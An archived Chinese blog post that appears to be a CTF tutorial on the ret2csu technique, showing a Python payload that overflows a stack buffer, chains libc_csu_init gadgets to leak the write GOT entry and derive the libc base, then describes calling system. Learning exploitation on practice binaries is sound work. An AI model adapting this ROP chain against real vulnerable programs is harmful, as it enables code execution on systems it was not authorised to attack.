---
title: 'pwn: ret2csu'
author: AlexD
blog_name: Alex
blog_url: https://alexdkfighter.github.io/
source_url: https://alexdkfighter.github.io/2024/12/22/pwn/ret2csu
published_at: '2024-12-21'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags:
- pwn基础
summary: '也是今天刚搞懂，先写了再说 使用的原因 其实csu指的是每个程序一定会有的函数: libc_csu_init 我们以这个ctf-challenge中的例子学习ret2csu 这是IDA逆向之后的csu函数的一部分 也是我们所需要的部分
  我们可以看到下面的pop可以帮我们控制寄存器， 同时，上面的mov也可以补充下面无法...'
license: 版权归原作者所有
content_hash: sha256:6d7b48fdc2022dd48ce4896bdf999dd00ffe28cd3b6ef6f33d516c675e076f64
---

> **原文标题**：pwn: ret2csu
> **作者 / 博客**：AlexD（[Alex](https://alexdkfighter.github.io/)）
> **原文链接**：<https://alexdkfighter.github.io/2024/12/22/pwn/ret2csu>
> **发布日期**：2024-12-21 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

也是今天刚搞懂，先写了再说

## 使用的原因

其实csu指的是每个程序一定会有的函数: libc_csu_init

我们以这个ctf-challenge中的例子学习[ret2csu](https://github.com/alexdkfighter/CTFblog-challenge/tree/main/ret2csu)

[![libc_csu_init](./images/01.webp)](https://postimg.cc/qgxXkVnp)
这是IDA逆向之后的csu函数的一部分
也是我们所需要的部分

我们可以看到下面的pop可以帮我们控制寄存器，
同时，上面的mov也可以补充下面无法控制的部分寄存器

> 当然，你应该也发现了我的示例里有两个脚本，exp1没有使用csu，
> 而是直接控制了寄存器，这是因为在这个示例里rdx的值足够大（大于8），也就足够输出我们需要的got表值了。如果在其他情况下，那exp1则是无效的。

还有一点就是，我的示例里用的是我本地的libc，而不是附件里面的，如果你无法打通，请参考ret2libc相关知识，将脚本适当调整（在栈上fmt学习也用到了）

## 控制csu泄露got表

```python
csu1 = 0x40061A
csu2 = 0x400600
write_addr = elf.got['write']
main_addr = elf.symbols['main']

def csu(rbx, rbp, r12, r13, r14, r15, last):
    payload = b'a' * 0x88
    payload += p64(csu1) + p64(rbx) + p64(rbp) + p64(r12) + p64(r13) + p64(r14) + p64(r15)
    payload += p64(csu2)
    payload += b'a' * 0x38
    payload += p64(last)
    p.send(payload)
    sleep(1)

csu(0, 1, write_addr, 8, write_addr, 1, main_addr)
```

r13、r14、r15根据这一部分的csu
[![2024-12-22-154842.png](./images/02.webp)](https://postimg.cc/k66JTmmK)
其实就是在控制rdx、rsi、rdi，同时如果我们让rbx为0，那我们call时就自然调用的是r12的函数，也就是我设定的write
cmp要求我们要rbx跟rbp最后一样，否则将会再次调用，这不符合我们的预期。一开始我们让rbx为0，有个add之后我们的rbx变为了1，所以我们rbp也取1。
前面的b’a’是为了溢出，第二个呢？
第二个是因为不再次运行这个部分的程序
[![2024-12-22-160513.png](./images/03.webp)](https://postimg.cc/f3XZdvjf)
只保留retn，一共7*8个字节
这样我们就填充retn为我们所需要的main的地址（为了再次调用函数，我这里图省事就没再用csu了）
同时也输出了我们所需要的got表地址
进而得到libc基址

## 最后

后面的部分其实就是正常的使用寄存器控制参数调用system函数了，难度不高
